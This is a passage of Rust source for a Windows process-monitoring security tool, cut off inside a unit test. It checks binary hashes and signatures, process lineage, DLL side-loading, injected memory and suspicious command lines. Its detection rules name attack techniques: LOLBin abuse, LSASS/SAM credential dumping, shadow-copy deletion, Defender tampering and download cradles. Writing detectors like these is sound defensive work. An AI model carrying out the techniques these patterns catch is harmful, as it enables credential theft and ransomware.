use std::collections::{HashMap, HashSet};
use std::ffi::c_void;
use std::io::Read;
use std::path::Path;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use sha2::{Digest, Sha256};
use windows::Win32::Foundation::{CloseHandle, FILETIME, HANDLE, HMODULE};
use windows::Win32::System::Diagnostics::ToolHelp::{
    CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W, TH32CS_SNAPPROCESS,
};
use windows::Win32::System::Memory::{
    VirtualQueryEx, MEMORY_BASIC_INFORMATION, MEM_COMMIT, MEM_PRIVATE, PAGE_EXECUTE_READ,
    PAGE_EXECUTE_READWRITE,
};
use windows::Win32::System::ProcessStatus::{K32EnumProcessModulesEx, K32GetModuleFileNameExW};
use windows::Win32::System::Threading::{
    GetProcessTimes, OpenProcess, PROCESS_QUERY_INFORMATION, PROCESS_QUERY_LIMITED_INFORMATION,
    PROCESS_VM_READ,
};

use crate::db::KnownAppIdentity;
use crate::trust::{file_stamp, verify_file_signature, SignatureStatus};

const OFFICE_OR_READER_PARENTS: &[&str] = &[
    "winword.exe",
    "excel.exe",
    "powerpnt.exe",
    "outlook.exe",
    "acrord32.exe",
    "acrobat.exe",
    "foxitreader.exe",
    "onenote.exe",
    "mspub.exe",
];

const SHELL_OR_LOLBIN_CHILDREN: &[&str] = &[
    "powershell.exe",
    "pwsh.exe",
    "cmd.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "certutil.exe",
    "bitsadmin.exe",
];

const SERVICE_PARENTS: &[&str] = &["wmiprvse.exe", "services.exe", "svchost.exe", "taskeng.exe"];

const BROWSER_OR_EXPLORER_PARENTS: &[&str] = &[
    "chrome.exe",
    "msedge.exe",
    "firefox.exe",
    "brave.exe",
    "explorer.exe",
];

const CLICKFIX_LOLBIN_CHILDREN: &[&str] = &[
    "mshta.exe",
    "wscript.exe",
    "cscript.exe",
    "regsvr32.exe",
    "certutil.exe",
    "bitsadmin.exe",
];

const KNOWN_JIT_HOSTS: &[&str] = &[
    "chrome.exe",
    "msedge.exe",
    "firefox.exe",
    "brave.exe",
    "opera.exe",
    "vivaldi.exe",
    "code.exe",
    "cursor.exe",
    "windsurf.exe",
    "discord.exe",
    "slack.exe",
    "teams.exe",
    "ms-teams.exe",
    "spotify.exe",
    "steamwebhelper.exe",
    "obsidian.exe",
    "telegram.exe",
    "postman.exe",
    "notion.exe",
    "figma.exe",
    "signal.exe",
    "1password.exe",
    "claude.exe",
    "insomnia.exe",
    "githubdesktop.exe",
    "node.exe",
    "bun.exe",
    "deno.exe",
    "python.exe",
    "pythonw.exe",
    "wasmtime.exe",
    "ruby.exe",
    "julia.exe",
    "java.exe",
    "javaw.exe",
    "dotnet.exe",
    "powershell.exe",
    "pwsh.exe",
];

/// Runtime DLLs whose presence in a validly signed process proves it embeds a legitimate JIT engine
/// (Chromium/CEF/Electron, WebView2, .NET CLR, JVM, SpiderMonkey, Flutter).
const KNOWN_JIT_MODULES: &[&str] = &[
    "libcef.dll",
    "webview2loader.dll",
    "clrjit.dll",
    "coreclr.dll",
    "jvm.dll",
    "mozjs.dll",
    "v8.dll",
    "flutter_windows.dll",
    "node.dll",
];

fn is_writable_windows_subdir(lower: &str) -> bool {
    lower.contains(r"\windows\temp\")
        || lower.contains(r"\windows\tasks\")
        || lower.contains(r"\windows\tracing\")
        || lower.contains(r"\windows\registration\crmlog\")
        || lower.contains(r"\spool\drivers\color\")
        || lower.contains(r"\syswow64\tasks\")
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum MutationCheck {
    Unchanged,
    TrustedVendorUpdate,
    /// Unsigned allowed binary changed on disk (e.g. local dev rebuild); warn without auto-ban.
    UnsignedModified {
        old_hash: String,
        new_hash: String,
    },
    Tampered {
        old_hash: String,
        new_hash: String,
    },
}

/// Stream-hash an executable file on disk with SHA-256 (64 KB chunks).
pub fn compute_file_sha256(path: &Path) -> Option<String> {
    let mut file = std::fs::File::open(path).ok()?;
    let mut hasher = Sha256::new();
    let mut buf = [0u8; 65_536];
    loop {
        let n = file.read(&mut buf).ok()?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
    }
    let digest = hasher.finalize();
    Some(digest.iter().map(|b| format!("{b:02x}")).collect())
}

fn parse_composite_thumbprint(tp: &str) -> (&str, Option<&str>) {
    let (leaf, rest) = tp.split_once('|').unwrap_or((tp, ""));
    let publisher = rest.split('|').find_map(|part| {
        part.strip_prefix("pub:")
            .map(str::trim)
            .filter(|s| !s.is_empty())
    });
    (leaf, publisher)
}

/// Binary Mutation Guard: detect when a previously Allowed executable changes its SHA-256 hash.
/// - Unsigned -> Unsigned: returns `UnsignedModified` (warn only, never auto-ban dev rebuilds).
/// - Signed -> Signed: allows `TrustedVendorUpdate` ONLY when leaf thumbprint matches OR
///   normalized publisher identity matches (`<leaf>|pub:<publisher>|root:<root>`). Bare Root CA
///   equality is explicitly rejected to stop cross-publisher stolen-cert bypasses.
pub fn check_binary_mutation(
    prev: &KnownAppIdentity,
    current_sha256: &str,
    current_sig: &SignatureStatus,
) -> MutationCheck {
    if prev.decision != "allow" {
        return MutationCheck::Unchanged;
    }
    let Some(ref old_hash) = prev.sha256 else {
        return MutationCheck::Unchanged;
    };
    if old_hash.eq_ignore_ascii_case(current_sha256) {
        return MutationCheck::Unchanged;
    }
    // Wait until signature verification finishes before accusing an app of tampering.
    if matches!(current_sig, SignatureStatus::Pending) {
        return MutationCheck::Unchanged;
    }

    // Unsigned allowed binary modified on disk (e.g., local compiler rebuild) -> soft warning only.
    if prev.signer_thumbprint.is_none() && !matches!(current_sig, SignatureStatus::Signed { .. }) {
        return MutationCheck::UnsignedModified {
            old_hash: old_hash.clone(),
            new_hash: current_sha256.to_string(),
        };
    }

    if let (
        Some(prev_tp),
        SignatureStatus::Signed {
            publisher: curr_pub_raw,
            thumbprint: Some(curr_tp),
            ..
        },
    ) = (prev.signer_thumbprint.as_deref(), current_sig)
    {
        if prev_tp.eq_ignore_ascii_case(curr_tp) {
            return MutationCheck::TrustedVendorUpdate;
        }
        let (prev_leaf, prev_pub) = parse_composite_thumbprint(prev_tp);
        let (curr_leaf, curr_pub) = parse_composite_thumbprint(curr_tp);
        if prev_leaf.eq_ignore_ascii_case(curr_leaf) {
            return MutationCheck::TrustedVendorUpdate;
        }
        let curr_pub_eff = curr_pub.or_else(|| {
            let p = curr_pub_raw.trim();
            (!p.is_empty()).then_some(p)
        });
        if let (Some(pp), Some(cp)) = (prev_pub, curr_pub_eff) {
            if pp.eq_ignore_ascii_case(cp) {
                return MutationCheck::TrustedVendorUpdate;
            }
        }
    }

    MutationCheck::Tampered {
        old_hash: old_hash.clone(),
        new_hash: current_sha256.to_string(),
    }
}

/// Snapshot of Windows parent-child process relationships via `CreateToolhelp32Snapshot`.
pub struct ProcessLineageTable {
    entries: HashMap<u32, (String, u32)>,
    last_refresh: Instant,
}

impl ProcessLineageTable {
    pub fn new() -> Self {
        let mut t = Self {
            entries: HashMap::new(),
            last_refresh: Instant::now() - Duration::from_secs(60),
        };
        t.refresh();
        t
    }

    pub fn refresh_if_stale(&mut self) {
        if self.last_refresh.elapsed() >= Duration::from_secs(2) {
            self.refresh();
        }
    }

    pub fn refresh(&mut self) {
        self.last_refresh = Instant::now();
        unsafe {
            let Ok(snap) = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0) else {
                return;
            };
            let mut pe = PROCESSENTRY32W {
                dwSize: std::mem::size_of::<PROCESSENTRY32W>() as u32,
                ..Default::default()
            };
            let mut map = HashMap::with_capacity(256);
            if Process32FirstW(snap, &mut pe).is_ok() {
                loop {
                    let end = pe
                        .szExeFile
                        .iter()
                        .position(|&c| c == 0)
                        .unwrap_or(pe.szExeFile.len());
                    let name = String::from_utf16_lossy(&pe.szExeFile[..end]);
                    map.insert(pe.th32ProcessID, (name, pe.th32ParentProcessID));
                    if Process32NextW(snap, &mut pe).is_err() {
                        break;
                    }
                }
            }
            let _ = CloseHandle(snap);
            self.entries = map;
        }
    }

    pub fn parent_name_of(&self, pid: u32) -> Option<String> {
        let &(_, ppid) = self.entries.get(&pid)?;
        self.entries.get(&ppid).map(|(name, _)| name.clone())
    }
}

impl Default for ProcessLineageTable {
    fn default() -> Self {
        Self::new()
    }
}

/// Flag suspicious parent-child process lineage chains associated with phishing macros,
/// living-off-the-land execution, and service abuse.
pub fn detect_suspicious_lineage(
    app_name: &str,
    app_path: &str,
    parent_name: Option<&str>,
    has_external_net: bool,
) -> Option<String> {
    let parent = parent_name?.to_lowercase();
    let child = app_name.to_lowercase();
    let path_lower = app_path.to_lowercase();

    if OFFICE_OR_READER_PARENTS.iter().any(|&p| p == parent) {
        if SHELL_OR_LOLBIN_CHILDREN.iter().any(|&c| c == child) {
            return Some(format!(
                "Document/Office app ({parent}) spawned script/shell ({child})"
            ));
        }
        if BROWSER_OR_EXPLORER_PARENTS.iter().any(|&p| p == parent)
            && CLICKFIX_LOLBIN_CHILDREN.iter().any(|&c| c == child)
        {
            return Some(format!(
                "Suspicious ClickFix/LNK execution: {parent} spawned LOLBin ({child})"
            ));
        }

        if has_external_net
            && !matches!(
                child.as_str(),
                "chrome.exe" | "msedge.exe" | "firefox.exe" | "brave.exe" | "teams.exe"
            )
        {
            return Some(format!(
                "Document/Office app ({parent}) spawned unexpected network child ({child})"
            ));
        }
    }

    if BROWSER_OR_EXPLORER_PARENTS.iter().any(|&p| p == parent)
        && CLICKFIX_LOLBIN_CHILDREN.iter().any(|&c| c == child)
    {
        return Some(format!(
            "Suspicious ClickFix/LNK execution: {parent} spawned LOLBin ({child})"
        ));
    }

    if has_external_net
        && SERVICE_PARENTS.iter().any(|&p| p == parent)
        && (path_lower.contains(r"\users\")
            || path_lower.contains(r"\temp\")
            || path_lower.contains(r"\public\"))
    {
        return Some(format!(
            "System service ({parent}) spawned user-writable network binary ({child})"
        ));
    }

    None
}

#[derive(Debug, Clone, Default)]
pub struct DeepScanResult {
    pub sha256: Option<String>,
    pub dll_sideload: Option<String>,
    pub unbacked_rwx: Option<String>,
    pub suspicious_cmdline: Option<String>,
}

struct ScanJob {
    pid: u32,
    create_time: u64,
    app_path: String,
    app_name: String,
    is_signed: bool,
}

fn is_risky_dropper_dir(path_lower: &str) -> bool {
    path_lower.contains(r"\appdata\local\temp\")
        || path_lower.contains(r"\windows\temp\")
        || path_lower.contains(r"\downloads\")
        || path_lower.contains(r"\users\public\")
        || path_lower.contains(r"\$recycle.bin\")
}

const DEEP_SCAN_TTL: Duration = Duration::from_secs(300);

/// Non-blocking background worker performing SHA-256 hashing (validated by `(size, mtime)`),
/// DLL Side-Loading inspection (`K32EnumProcessModulesEx`), and unbacked `RWX` / `RW->RX` memory
/// scanning (`VirtualQueryEx`), keyed by `(pid, create_time)` with a 5-minute TTL so late
/// process injection is caught.
type DeepScanCache = Arc<Mutex<HashMap<(u32, u64), (DeepScanResult, Instant)>>>;

pub struct DeepProcessScanner {
    results: DeepScanCache,
    inflight: Arc<Mutex<HashSet<(u32, u64)>>>,
    tx: std::sync::mpsc::SyncSender<ScanJob>,
}

impl DeepProcessScanner {
    pub fn new() -> Self {
        let results = Arc::new(Mutex::new(HashMap::new()));
        let inflight = Arc::new(Mutex::new(HashSet::new()));
        let (tx, rx) = std::sync::mpsc::sync_channel::<ScanJob>(256);

        let res_bg = Arc::clone(&results);
        let inf_bg = Arc::clone(&inflight);
        let _ = std::thread::Builder::new()
            .name("tete-forensics-worker".into())
            .spawn(move || {
                let mut hash_cache: HashMap<String, (Option<(u64, u64)>, String)> = HashMap::new();
                while let Ok(job) = rx.recv() {
                    let path_key = job.app_path.to_lowercase();
                    let in_risky_dir = is_risky_dropper_dir(&path_key);
                    let cur_stamp = file_stamp(Path::new(&job.app_path));
                    let sha256 = if let Some((cached_stamp, cached_hash)) =
                        hash_cache.get(&path_key)
                    {
                        if *cached_stamp == cur_stamp && cur_stamp.is_some() {
                            Some(cached_hash.clone())
                        } else if let Some(computed) = compute_file_sha256(Path::new(&job.app_path))
                        {
                            hash_cache.insert(path_key.clone(), (cur_stamp, computed.clone()));
                            Some(computed)
                        } else {
                            None
                        }
                    } else if let Some(computed) = compute_file_sha256(Path::new(&job.app_path)) {
                        if hash_cache.len() > 1024 {
                            hash_cache.clear();
                        }
                        hash_cache.insert(path_key, (cur_stamp, computed.clone()));
                        Some(computed)
                    } else {
                        None
                    };

                    let (dll_sideload, has_jit_module) =
                        scan_process_modules_info(job.pid, &job.app_path, job.is_signed);
                    let unbacked_rwx = if job.is_signed && has_jit_module && !in_risky_dir {
                        None
                    } else {
                        scan_process_unbacked_rwx(job.pid, &job.app_name, job.is_signed)
                    };
                    let suspicious_cmdline = query_process_command_line(job.pid)
                        .and_then(|cmd| analyze_command_line(&job.app_name, &cmd));

                    let key = (job.pid, job.create_time);
                    if let Ok(mut map) = res_bg.lock() {
                        if map.len() > 1024 {
                            map.clear();
                        }
                        map.insert(
                            key,
                            (
                                DeepScanResult {
                                    sha256,
                                    dll_sideload,
                                    unbacked_rwx,
                                    suspicious_cmdline,
                                },
                                Instant::now(),
                            ),
                        );
                    }
                    if let Ok(mut inf) = inf_bg.lock() {
                        inf.remove(&key);
                    }
                }
            });

        Self {
            results,
            inflight,
            tx,
        }
    }

    pub fn lookup_or_schedule(
        &self,
        pid: u32,
        create_time: u64,
        app_path: &str,
        app_name: &str,
        is_signed: bool,
    ) -> Option<DeepScanResult> {
        if pid <= 4 || app_path.starts_with("PID:") {
            return None;
        }
        let key = (pid, create_time);
        let mut stale_cached = None;
        if let Ok(map) = self.results.lock() {
            if let Some((found, ts)) = map.get(&key) {
                if ts.elapsed() < DEEP_SCAN_TTL {
                    return Some(found.clone());
                }
                stale_cached = Some(found.clone());
            }
        }
        if let Ok(mut inf) = self.inflight.lock() {
            if inf.insert(key)
                && self
                    .tx
                    .try_send(ScanJob {
                        pid,
                        create_time,
                        app_path: app_path.to_string(),
                        app_name: app_name.to_string(),
                        is_signed,
                    })
                    .is_err()
            {
                inf.remove(&key);
            }
        }
        stale_cached
    }
}

impl Default for DeepProcessScanner {
    fn default() -> Self {
        Self::new()
    }
}

/// Detect DLL Side-Loading: signed `.exe` loading an unsigned/invalid `.dll` from a user-writable
/// folder (including `C:\Windows\Temp\` / `Tasks\`).
pub fn scan_process_dll_sideloading(
    pid: u32,
    main_exe_path: &str,
    main_is_signed: bool,
) -> Option<String> {
    scan_process_modules_info(pid, main_exe_path, main_is_signed).0
}

fn scan_process_modules_info(
    pid: u32,
    main_exe_path: &str,
    main_is_signed: bool,
) -> (Option<String>, bool) {
    if !main_is_signed || pid <= 4 {
        return (None, false);
    }
    unsafe {
        let Ok(handle) = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, false, pid)
        else {
            return (None, false);
        };
        let mut modules = vec![HMODULE::default(); 256];
        let mut needed: u32 = 0;
        let mut ok = K32EnumProcessModulesEx(
            handle,
            modules.as_mut_ptr(),
            (modules.len() * std::mem::size_of::<HMODULE>()) as u32,
            &mut needed,
            0x03, // LIST_MODULES_ALL
        );
        let needed_count = (needed as usize) / std::mem::size_of::<HMODULE>();
        if ok.as_bool() && needed_count > modules.len() && needed_count <= 2048 {
            modules.resize(needed_count, HMODULE::default());
            ok = K32EnumProcessModulesEx(
                handle,
                modules.as_mut_ptr(),
                (modules.len() * std::mem::size_of::<HMODULE>()) as u32,
                &mut needed,
                0x03,
            );
        }
        let main_lower = main_exe_path.to_lowercase();
        let exe_dir_lower = Path::new(&main_lower)
            .parent()
            .map(|p| format!("{}\\", p.to_string_lossy().trim_end_matches('\\')));
        let exe_outside_trusted_roots = !main_lower.starts_with(r"c:\windows\")
            && !main_lower.starts_with(r"c:\program files\")
            && !main_lower.starts_with(r"c:\program files (x86)\");

        let mut finding = None;
        let mut has_jit_module = false;
        if ok.as_bool() {
            let count = ((needed as usize) / std::mem::size_of::<HMODULE>()).min(modules.len());
            let mut path_buf = [0u16; 512];
            for &hmod in &modules[..count] {
                let len = K32GetModuleFileNameExW(Some(handle), Some(hmod), &mut path_buf);
                if len == 0 {
                    continue;
                }
                let mod_path = String::from_utf16_lossy(&path_buf[..len as usize]);
                if mod_path.eq_ignore_ascii_case(main_exe_path) {
                    continue;
                }
                let lower = mod_path.to_lowercase();
                if !lower.ends_with(".dll") {
                    continue;
                }
                let dll_name = Path::new(&lower)
                    .file_name()
                    .and_then(|n| n.to_str())
                    .unwrap_or("");
                if KNOWN_JIT_MODULES.contains(&dll_name) {
                    has_jit_module = true;
                }
                // Check writable Windows subdirs BEFORE exempting `c:\windows\`.
                let writable_win = is_writable_windows_subdir(&lower);
                if !writable_win && lower.starts_with(r"c:\windows\") {
                    continue;
                }
                let in_writable = writable_win
                    || lower.contains(r"\users\")
                    || lower.contains(r"\temp\")
                    || lower.contains(r"\downloads\")
                    || lower.contains(r"\programdata\");
                let colocated_outside_roots = exe_outside_trusted_roots
                    && exe_dir_lower
                        .as_deref()
                        .is_some_and(|d| lower.starts_with(d));
                if finding.is_none() && (in_writable || colocated_outside_roots) {
                    let sig = verify_file_signature(Path::new(&mod_path));
                    if matches!(
                        sig,
                        SignatureStatus::Unsigned | SignatureStatus::Invalid { .. }
                    ) {
                        let orig_name = Path::new(&mod_path)
                            .file_name()
                            .and_then(|n| n.to_str())
                            .unwrap_or(&mod_path);
                        let loc_desc = if colocated_outside_roots && !in_writable {
                            "co-located outside Program Files/Windows"
                        } else {
                            "from writable path"
                        };
                        finding = Some(format!(
                            "Signed executable loaded unsigned/invalid DLL {loc_desc}: {orig_name}"
                        ));
                    }
                }
            }
        }
        let _ = CloseHandle(handle);
        (finding, has_jit_module)
    }
}

/// Scan a non-JIT process's virtual address space for private unbacked `PAGE_EXECUTE_READWRITE` regions
/// (strong indicator of Process Hollowing or in-memory shellcode injection).
pub fn scan_process_unbacked_rwx(
    pid: u32,
    app_name: &str,
    is_trusted_signed: bool,
) -> Option<String> {
    if pid <= 4 {
        return None;
    }
    let name_lower = app_name.to_lowercase();
    if is_trusted_signed && KNOWN_JIT_HOSTS.iter().any(|&j| j == name_lower) {
        return None;
    }
    unsafe {
        let Ok(handle) = OpenProcess(PROCESS_QUERY_INFORMATION, false, pid) else {
            return None;
        };
        let mut addr: usize = 0;
        let mut mbi = MEMORY_BASIC_INFORMATION::default();
        let mbi_size = std::mem::size_of::<MEMORY_BASIC_INFORMATION>();
        let mut finding = None;

        for _ in 0..32_768 {
            let ret = VirtualQueryEx(handle, Some(addr as *const c_void), &mut mbi, mbi_size);
            if ret == 0 || mbi.RegionSize == 0 {
                break;
            }
            let prot = mbi.Protect.0 & 0xFF;
            if mbi.State == MEM_COMMIT
                && mbi.Type == MEM_PRIVATE
                && prot == PAGE_EXECUTE_READWRITE.0
                && mbi.RegionSize >= 4096
            {
                finding = Some(format!(
                    "Unbacked private RWX memory region ({} KB at 0x{:X})",
                    mbi.RegionSize / 1024,
                    mbi.BaseAddress as usize
                ));
                break;
            }
            // Catch `VirtualAlloc(RW) -> VirtualProtect(RX)` shellcode in unsigned non-JIT processes.
            if !is_trusted_signed
                && mbi.State == MEM_COMMIT
                && mbi.Type == MEM_PRIVATE
                && prot == PAGE_EXECUTE_READ.0
                && mbi.RegionSize >= 65_536
            {
                finding = Some(format!(
                    "Unbacked private RX memory region ({} KB at 0x{:X}) in unsigned process",
                    mbi.RegionSize / 1024,
                    mbi.BaseAddress as usize
                ));
                break;
            }
            match addr.checked_add(mbi.RegionSize) {
                Some(next) if next > addr => addr = next,
                _ => break,
            }
        }
        let _ = CloseHandle(handle);
        finding
    }
}

#[repr(C)]
struct UnicodeString {
    length: u16,
    maximum_length: u16,
    buffer: *const u16,
}

#[link(name = "ntdll")]
extern "system" {
    fn NtQueryInformationProcess(
        process_handle: HANDLE,
        process_information_class: u32,
        process_information: *mut c_void,
        process_information_length: u32,
        return_length: *mut u32,
    ) -> i32;
}

/// Query a process's command line via `NtQueryInformationProcess(ProcessCommandLineInformation = 60)`
/// using only `PROCESS_QUERY_LIMITED_INFORMATION` (100% User-Mode, no WMI, no PEB walking).
pub fn query_process_command_line(pid: u32) -> Option<String> {
    const PROCESS_COMMAND_LINE_INFORMATION: u32 = 60;
    const STATUS_INFO_LENGTH_MISMATCH: i32 = 0xC000_0004u32 as i32;
    if pid <= 4 {
        return None;
    }
    unsafe {
        let handle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, pid).ok()?;
        let mut buf: Vec<u64> = vec![0u64; 512]; // 4096 bytes, 8-byte aligned
        let mut ret_len: u32 = 0;
        let mut status = NtQueryInformationProcess(
            handle,
            PROCESS_COMMAND_LINE_INFORMATION,
            buf.as_mut_ptr() as *mut c_void,
            (buf.len() * 8) as u32,
            &mut ret_len,
        );
        if status == STATUS_INFO_LENGTH_MISMATCH && ret_len > 0 && ret_len <= 131_072 {
            let needed_u64 = (ret_len as usize).div_ceil(8);
            buf.resize(needed_u64, 0u64);
            status = NtQueryInformationProcess(
                handle,
                PROCESS_COMMAND_LINE_INFORMATION,
                buf.as_mut_ptr() as *mut c_void,
                (buf.len() * 8) as u32,
                &mut ret_len,
            );
        }
        let _ = CloseHandle(handle);

        if status < 0 || buf.len() * 8 < std::mem::size_of::<UnicodeString>() {
            return None;
        }

        let ustr = &*(buf.as_ptr() as *const UnicodeString);
        if ustr.buffer.is_null() || ustr.length == 0 {
            return None;
        }
        let buf_start = buf.as_ptr() as usize;
        let buf_end = buf_start + buf.len() * 8;
        let str_start = ustr.buffer as usize;
        let str_len_bytes = ustr.length as usize;
        if str_start < buf_start
            || !str_start.is_multiple_of(2)
            || str_start
                .checked_add(str_len_bytes)
                .is_none_or(|e| e > buf_end)
        {
            return None;
        }
        let wide = std::slice::from_raw_parts(ustr.buffer, str_len_bytes / 2);
        let text = String::from_utf16_lossy(wide).trim().to_string();
        if text.is_empty() {
            None
        } else {
            Some(text)
        }
    }
}

fn compact_snippet(cmdline: &str) -> String {
    let collapsed: String = cmdline.split_whitespace().collect::<Vec<_>>().join(" ");
    if collapsed.chars().count() > 96 {
        let mut s: String = collapsed.chars().take(93).collect();
        s.push_str("...");
        s
    } else {
        collapsed
    }
}

/// Inspect a process command line for fileless download cradles, Base64/hidden shells,
/// obfuscation escapes, ransomware shadow-copy deletion, firewall tampering, and LSASS dumping.
pub fn analyze_command_line(app_name: &str, cmdline: &str) -> Option<String> {
    let lower = cmdline.to_lowercase();
    let app = app_name.to_lowercase();
    let snip = compact_snippet(cmdline);

    // 1. Ransomware shadow-copy / recovery destruction
    if (lower.contains("vssadmin") && lower.contains("delete") && lower.contains("shadow"))
        || (lower.contains("shadowcopy") && lower.contains("delete"))
        || (lower.contains("bcdedit")
            && (lower.contains("recoveryenabled") || lower.contains("bootstatuspolicy"))
            && (lower.contains(" no") || lower.contains("ignoreallfailures")))
        || (lower.contains("wbadmin")
            && lower.contains("delete")
            && (lower.contains("catalog") || lower.contains("systemstatebackup")))
    {
        return Some(format!(
            "Ransomware pre-encryption command (shadow copy / recovery deletion): {snip}"
        ));
    }

    // 2. Firewall / Defender defense tampering
    if (lower.contains("netsh")
        && (lower.contains("advfirewall") || lower.contains("firewall"))
        && (lower.contains(" off") || lower.contains("disable")))
        || lower.contains("disablerealtimemonitoring")
        || lower.contains("add-mppreference")
        || lower.contains("set-mppreference")
    {
        return Some(format!(
            "Defense-evasion command attempting to disable Firewall/Defender: {snip}"
        ));
    }

    // 3. Credential dumping (LSASS / SAM / NTDS)
    if (lower.contains("comsvcs.dll") && lower.contains("minidump"))
        || (lower.contains("procdump") && lower.contains("lsass"))
        || (lower.contains("reg")
            && lower.contains("save")
            && (lower.contains(r"hklm\sam")
                || lower.contains(r"hklm\security")
                || lower.contains(r"hklm\system")))
        || (lower.contains("ntdsutil") && lower.contains("ifm"))
    {
        return Some(format!(
            "Credential-dumping command targeting LSASS/SAM/NTDS: {snip}"
        ));
    }

    // 4. Encoded / hidden PowerShell payload
    let is_ps = app.contains("powershell")
        || app.contains("pwsh")
        || lower.contains("powershell")
        || lower.contains("pwsh");
    if is_ps {
        let has_encoded = lower.contains(" -enc ")
            || lower.contains(" -encodedcommand ")
            || lower.contains(" -ec ")
            || lower.contains(" -e ")
            || lower.contains(" -en ")
            || lower.contains("frombase64string");
        let has_hidden = lower.contains("-w hidden")
            || lower.contains("-w 1")
            || lower.contains("-windowstyle hidden")
            || lower.contains("-windowstyle 1")
            || lower.contains("-win hidden");
        if has_encoded {
            return Some(format!(
                "Encoded PowerShell payload execution detected: {snip}"
            ));
        }
        if has_hidden
            && (lower.contains("http://")
                || lower.contains("https://")
                || lower.contains("iex")
                || lower.contains("invoke-expression")
                || lower.contains("downloadstring")
                || lower.contains("bypass"))
        {
            return Some(format!(
                "Hidden-window PowerShell script/network execution: {snip}"
            ));
        }
    }

    // 5. Fileless download cradles & LOLBin proxy execution (Squiblydoo, mshta, certutil, bitsadmin)
    if ((lower.contains("downloadstring")
        || lower.contains("downloaddata")
        || lower.contains("net.webclient"))
        && (lower.contains("http://") || lower.contains("https://") || lower.contains("iex")))
        || ((lower.contains("iex(") || lower.contains("invoke-expression"))
            && (lower.contains("http://") || lower.contains("https://")))
        || (lower.contains("certutil")
            && (lower.contains("-urlcache")
                || lower.contains("-verifyctl")
                || lower.contains("-decode")))
        || (lower.contains("regsvr32")
            && (lower.contains("scrobj.dll") || lower.contains("/i:http")))
        || (lower.contains("schtasks") && lower.contains("/create"))
        || (lower.contains("msiexec") && (lower.contains("/i http") || lower.contains("/i \"http")))
        || (lower.contains("mshta")
            && (lower.contains("http://")
                || lower.contains("https://")
                || lower.contains("vbscript:")
                || lower.contains("javascript:")))
        || (lower.contains("rundll32")
            && (lower.contains("javascript:") || lower.contains("mshtml,runhtmlapplication")))
        || (lower.contains("bitsadmin")
            && (lower.contains("/transfer") || lower.contains("/addfile"))
            && lower.contains("http"))
    {
        return Some(format!(
            "Fileless download cradle / LOLBin proxy command: {snip}"
        ));
    }

    // 6. Heavy command obfuscation density (carets `^`, backticks `` ` ``, or `[char]` assembly)
    let caret_count = cmdline.bytes().filter(|&b| b == b'^').count();
    let backtick_count = cmdline.bytes().filter(|&b| b == b'`').count();
    let char_cast_count = lower.matches("[char]").count();
    if caret_count >= 6 || backtick_count >= 6 || char_cast_count >= 3 {
        return Some(format!(
            "Heavily obfuscated command line (^={caret_count}, `={backtick_count}, [char]={char_cast_count}): {snip}"
        ));
    }

    None
}

fn filetime_to_u64(ft: FILETIME) -> u64 {
    ((ft.dwHighDateTime as u64) << 32) | (ft.dwLowDateTime as u64)
}

/// Lightweight per-`(PID, create_time)` CPU utilization tracker using `GetProcessTimes` (`100ns` ticks).
/// Used by the cross-domain cryptojacking detector to correlate sustained CPU burn with micro-flows.
#[derive(Default)]
pub struct ProcessCpuTracker {
    prev: HashMap<(u32, u64), (u64, Instant, Option<Instant>)>,
}

impl ProcessCpuTracker {
    /// Sample single-core-equivalent CPU% (`100.0` = 1 saturated logical core) and
    /// sustained high-CPU duration in whole seconds (`>= 65%`, capped at 255s).
    pub fn sample_cpu(&mut self, pid: u32) -> (f32, u8) {
        if pid <= 4 {
            return (0.0, 0);
        }
        let Some((create_time, total_100ns)) = query_process_times_100ns(pid) else {
            return (0.0, 0);
        };
        let now = Instant::now();
        if self.prev.len() > 2048 {
            self.prev.clear();
        }
        let key = (pid, create_time);
        match self.prev.get_mut(&key) {
            Some((prev_ticks, prev_ts, high_since)) => {
                let elapsed_secs = now.duration_since(*prev_ts).as_secs_f64();
                if elapsed_secs < 0.15 {
                    let dur = high_since
                        .map(|s| now.duration_since(s).as_secs().min(255) as u8)
                        .unwrap_or(0);
                    return (0.0, dur);
                }
                let delta_100ns = total_100ns.saturating_sub(*prev_ticks);
                let cpu_secs = delta_100ns as f64 / 10_000_000.0;
                let cpu_pct = ((cpu_secs / elapsed_secs) * 100.0) as f32;
                *prev_ticks = total_100ns;
                *prev_ts = now;
                if cpu_pct >= 65.0 {
                    let start = *high_since.get_or_insert(now);
                    let dur = now.duration_since(start).as_secs().min(255) as u8;
                    (cpu_pct, dur)
                } else if cpu_pct < 45.0 {
                    *high_since = None;
                    (cpu_pct, 0)
                } else {
                    let dur = high_since
                        .map(|s| now.duration_since(s).as_secs().min(255) as u8)
                        .unwrap_or(0);
                    (cpu_pct, dur)
                }
            }
            None => {
                self.prev.insert(key, (total_100ns, now, None));
                (0.0, 0)
            }
        }
    }

    pub fn prune(&mut self) {
        self.prev
            .retain(|_, (_, ts, _)| ts.elapsed() <= Duration::from_secs(120));
    }
}

fn query_process_times_100ns(pid: u32) -> Option<(u64, u64)> {
    unsafe {
        let handle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, pid).ok()?;
        let mut creation = FILETIME::default();
        let mut exit = FILETIME::default();
        let mut kernel = FILETIME::default();
        let mut user = FILETIME::default();
        let ok = GetProcessTimes(handle, &mut creation, &mut exit, &mut kernel, &mut user).is_ok();
        let _ = CloseHandle(handle);
        if ok {
            Some((
                filetime_to_u64(creation),
                filetime_to_u64(kernel).saturating_add(filetime_to_u64(user)),
            ))
        } else {
            None
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sha256_and_binary_mutation_guard() {
        let exe = std::env::current_exe().unwrap();
        let h1 = compute_file_sha256(&exe).expect("hash");
        assert_eq!(h1.len(), 64);

        let identity = KnownAppIdentity {
            decision: "allow".into(),
            sha256: Some("aaaa".into()),
            signer_thumbprint: Some("thumb_vendor_a".into()),
        };

        // 1. Same hash -> Unchanged
        assert_eq!(
            check_binary_mutation(&identity, "aaaa", &SignatureStatus::Unsigned),
            MutationCheck::Unchanged
        );

